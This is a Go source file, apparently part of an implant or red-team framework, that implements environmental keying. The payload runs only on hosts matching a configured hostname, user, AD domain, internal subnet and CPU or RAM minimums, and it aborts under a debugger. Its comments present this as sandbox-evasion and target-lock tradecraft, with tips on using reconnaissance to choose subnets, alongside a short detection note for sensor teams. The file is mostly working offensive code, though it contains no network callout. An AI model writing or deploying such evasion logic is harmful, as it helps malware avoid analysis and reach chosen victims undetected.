package evasion

import (
	"fmt"
	"net"
	"os"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
)

// KeyingConfig describes environmental keying constraints. Execution only
// proceeds when the host matches EVERY populated constraint; empty fields are
// "don't care". This is the classic sandbox/analysis-evasion + target-lock
// technique: a sample detonated in an unintended environment simply exits.
//
// Detection guidance: environmental keying manifests as a process that queries
// host identity (hostname, username, CPU count, domain) and then exits quickly
// without further activity. Sensor teams should watch for short-lived processes
// that read /proc/cpuinfo, /proc/self/status, or call GetComputerName/
// GetUserName immediately before exit.
type KeyingConfig struct {
	// RequireHostname, if set, must equal the host's name (case-insensitive).
	RequireHostname string `json:"require_hostname,omitempty" yaml:"require_hostname,omitempty"`
	// RequireUsername, if set, must equal the current user (case-insensitive).
	RequireUsername string `json:"require_username,omitempty" yaml:"require_username,omitempty"`
	// RequireDomainSuffix, if set, must be a suffix of the host FQDN/hostname.
	RequireDomainSuffix string `json:"require_domain_suffix,omitempty" yaml:"require_domain_suffix,omitempty"`
	// RequireDomainJoined, if true, requires the host to be joined to an Active
	// Directory / enterprise domain — a strong "this is a real corporate box,
	// not a throwaway sandbox/analyst VM" signal. Detection is AUTHORITATIVE on
	// Windows (NetGetJoinInformation → NetSetupDomainName) and POSITIVE-ONLY /
	// best-effort on Linux (realm/SSSD/winbind join artifacts). Where membership
	// cannot be determined (macOS, or a Linux host with no readable join
	// artifact) the check is SKIPPED, not failed — absence of evidence is not
	// evidence of absence, and we never fail closed on an unknowable. See
	// RestGaps for the per-platform contract.
	RequireDomainJoined bool `json:"require_domain_joined,omitempty" yaml:"require_domain_joined,omitempty"`
	// RequireIPCIDR, if set, requires at least one of the host's non-loopback
	// interface IPs to fall inside one of these CIDR ranges (comma/space
	// separated, e.g. "10.0.0.0/8, 192.168.10.0/24"). This locks the payload to
	// a target network segment: reconnaissance (a canary token / tracking pixel
	// that captures the target's egress IP, or known internal subnets) tells you
	// which range to bind to. Only the LOCAL interface addresses are inspected —
	// no outbound "what's my IP" call is made (that would be a network tell), so
	// this keys on internal RFC-1918 subnets, not the public egress IP.
	RequireIPCIDR string `json:"require_ip_cidr,omitempty" yaml:"require_ip_cidr,omitempty"`
	// MinCPUs, if > 0, requires at least this many logical CPUs (sandboxes are
	// often provisioned with 1-2 cores).
	MinCPUs int `json:"min_cpus,omitempty" yaml:"min_cpus,omitempty"`
	// MinMemoryMB, if > 0, requires at least this much RAM (best-effort; skipped
	// on platforms where it cannot be read).
	MinMemoryMB int `json:"min_memory_mb,omitempty" yaml:"min_memory_mb,omitempty"`
	// AbortIfDebugged aborts when a debugger/tracer is attached.
	AbortIfDebugged bool `json:"abort_if_debugged" yaml:"abort_if_debugged"`
}

// KeyResult reports the outcome of a keying evaluation.
type KeyResult struct {
	OK      bool
	Reason  string // populated when OK == false
	Checked []string
}

// Evaluate runs every configured constraint against the live host and returns
// whether execution should proceed. It never panics; a check that cannot be
// performed on the current platform is skipped (recorded in Checked with a
// "skipped:" prefix) rather than treated as a failure.
func (k KeyingConfig) Evaluate() KeyResult {
	res := KeyResult{OK: true}

	if k.RequireHostname != "" {
		host, err := os.Hostname()
		res.Checked = append(res.Checked, "hostname")
		if err != nil || !strings.EqualFold(shortHost(host), shortHost(k.RequireHostname)) {
			return fail(res, fmt.Sprintf("hostname mismatch (want %q)", k.RequireHostname))
		}
	}

	if k.RequireUsername != "" {
		res.Checked = append(res.Checked, "username")
		if !strings.EqualFold(currentUser(), k.RequireUsername) {
			return fail(res, fmt.Sprintf("username mismatch (want %q)", k.RequireUsername))
		}
	}

	if k.RequireDomainSuffix != "" {
		host, _ := os.Hostname()
		res.Checked = append(res.Checked, "domain_suffix")
		if !strings.HasSuffix(strings.ToLower(host), strings.ToLower(k.RequireDomainSuffix)) {
			return fail(res, fmt.Sprintf("domain suffix mismatch (want %q)", k.RequireDomainSuffix))
		}
	}

	if k.RequireIPCIDR != "" {
		nets := parseCIDRList(k.RequireIPCIDR)
		if len(nets) == 0 {
			// No parseable CIDR in the field — can't evaluate, don't fail closed
			// on an operator typo; record it as skipped so it's visible.
			res.Checked = append(res.Checked, "skipped:ip_cidr")
		} else {
			res.Checked = append(res.Checked, "ip_cidr")
			if !hostIPInAny(nets) {
				return fail(res, fmt.Sprintf("no host IP in required range(s) %q", k.RequireIPCIDR))
			}
		}
	}

	if k.RequireDomainJoined {
		joined, ok := domainJoined()
		if !ok {
			// Couldn't determine membership on this platform (macOS, or a Linux
			// host with no readable join artifact) — record it and move on rather
			// than fail closed on an unknowable.
			res.Checked = append(res.Checked, "skipped:domain_joined")
		} else {
			res.Checked = append(res.Checked, "domain_joined")
			if !joined {
				return fail(res, "host is not domain-joined")
			}
		}
	}

	if k.MinCPUs > 0 {
		res.Checked = append(res.Checked, "min_cpus")
		if runtime.NumCPU() < k.MinCPUs {
			return fail(res, fmt.Sprintf("too few CPUs (%d < %d)", runtime.NumCPU(), k.MinCPUs))
		}
	}

	if k.MinMemoryMB > 0 {
		mb, ok := totalMemoryMB()
		if !ok {
			res.Checked = append(res.Checked, "skipped:min_memory")
		} else {
			res.Checked = append(res.Checked, "min_memory")
			if mb < k.MinMemoryMB {
				return fail(res, fmt.Sprintf("too little RAM (%d MB < %d MB)", mb, k.MinMemoryMB))
			}
		}
	}

	if k.AbortIfDebugged {
		dbg, ok := debuggerPresent()
		if !ok {
			res.Checked = append(res.Checked, "skipped:debugger")
		} else {
			res.Checked = append(res.Checked, "debugger")
			if dbg {
				return fail(res, "debugger/tracer attached")
			}
		}
	}

	return res
}

// DebuggerPresent reports whether a debugger/tracer is attached. The second
// return is false when the check cannot be performed on the current platform
// (absence of evidence, not evidence of absence). Exported so the canary
// self-check can reuse the same platform detector environmental keying uses.
func DebuggerPresent() (bool, bool) { return debuggerPresent() }

// TotalMemoryMB returns total physical RAM in MB. The second return is false when
// it cannot be read on the current platform. Exported for the canary self-check's
// sandbox heuristic (sandboxes are often thin on RAM).
func TotalMemoryMB() (int, bool) { return totalMemoryMB() }

// DomainJoined reports whether the host is joined to an AD/enterprise domain. The
// second return is false where membership cannot be determined (macOS, or a Linux
// host with no readable join artifact). Exported for the canary self-check.
func DomainJoined() (bool, bool) { return domainJoined() }

// DomainReads counts how many times the platform domain-name reader actually
// ran in this process. It exists so a test can assert the once-per-process
// guarantee; nothing in the implant reads it.
var DomainReads atomic.Int32

var (
	domainOnce sync.Once
	domainName string
	domainHow  string
	domainOK   bool
)

// DomainName returns the AD/enterprise domain this host is joined to, read
// passively from what the OS already holds — no process is spawned and nothing
// touches the network. how names the source: "netapi32" | "krb5" | "sssd" |
// "samba", or "skipped" when ok is false. These strings are lower-case on
// purpose: the console's adsight.FromInfo matches them case-sensitively and
// fails closed.
//
// ok is false whenever the name cannot be established, and that means "could
// not tell", never "not joined": a Linux process that sees the SSSD config
// exists but may not read it, a macOS host (see keying_domain_other.go), and a
// Windows workgroup box all land here. A name with no dot is never returned
// (see acceptDomain), so a NetBIOS-style single label cannot be presented to
// the operator as a domain.
//
// The read happens once per process and is cached: on Windows the netapi32.dll
// load is the only artifact this produces, and once is once.
func DomainName() (name, how string, ok bool) {
	domainOnce.Do(func() {
		DomainReads.Add(1)
		domainName, domainHow, domainOK = acceptDomain(readDomainName())
	})
	return domainName, domainHow, domainOK
}

// acceptDomain is the platform-independent gate on whatever a platform reader
// found: the name must look like a DNS domain — at least two non-empty labels,
// no whitespace. A single label is a NetBIOS or workgroup-style name; showing
// it as a confident domain node is the failure this feature must not have, so
// no platform gets to bypass this.
func acceptDomain(name, how string, ok bool) (string, string, bool) {
	if !ok || !looksLikeDomain(name) {
		return "", "skipped", false
	}
	return name, how, true
}

func looksLikeDomain(name string) bool {
	if strings.ContainsAny(name, " \t\r\n") {
		return false
	}
	labels := strings.Split(name, ".")
	if len(labels) < 2 {
		return false
	}
	for _, l := range labels {
		if l == "" {
			return false
		}
	}
	return true
}

func fail(res KeyResult, reason string) KeyResult {
	res.OK = false
	res.Reason = reason
	return res
}

// parseCIDRList parses a comma/space-separated list of CIDR ranges, silently
// dropping entries that don't parse (an operator typo shouldn't panic).
func parseCIDRList(s string) []*net.IPNet {
	var out []*net.IPNet
	for _, f := range strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == ' ' || r == '\t' }) {
		if _, n, err := net.ParseCIDR(f); err == nil {
			out = append(out, n)
		}
	}
	return out
}

// hostIPInAny reports whether any non-loopback IP bound to a local interface
// falls inside one of the given networks. It reads only local interface
// addresses — it makes no outbound call — so it keys on the internal subnet.
func hostIPInAny(nets []*net.IPNet) bool {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return false
	}
	for _, a := range addrs {
		var ip net.IP
		switch v := a.(type) {
		case *net.IPNet:
			ip = v.IP
		case *net.IPAddr:
			ip = v.IP
		}
		if ip == nil || ip.IsLoopback() {
			continue
		}
		for _, n := range nets {
			if n.Contains(ip) {
				return true
			}
		}
	}
	return false
}

// shortHost strips any DNS domain so "host.corp.local" compares equal to "host".
func shortHost(h string) string {
	if i := strings.IndexByte(h, '.'); i >= 0 {
		return h[:i]
	}
	return h
}

func currentUser() string {
	// Avoid os/user (cgo on some platforms); env vars are sufficient and portable.
	for _, k := range []string{"USER", "USERNAME", "LOGNAME"} {
		if v := os.Getenv(k); v != "" {
			return v
		}
	}
	return ""
}
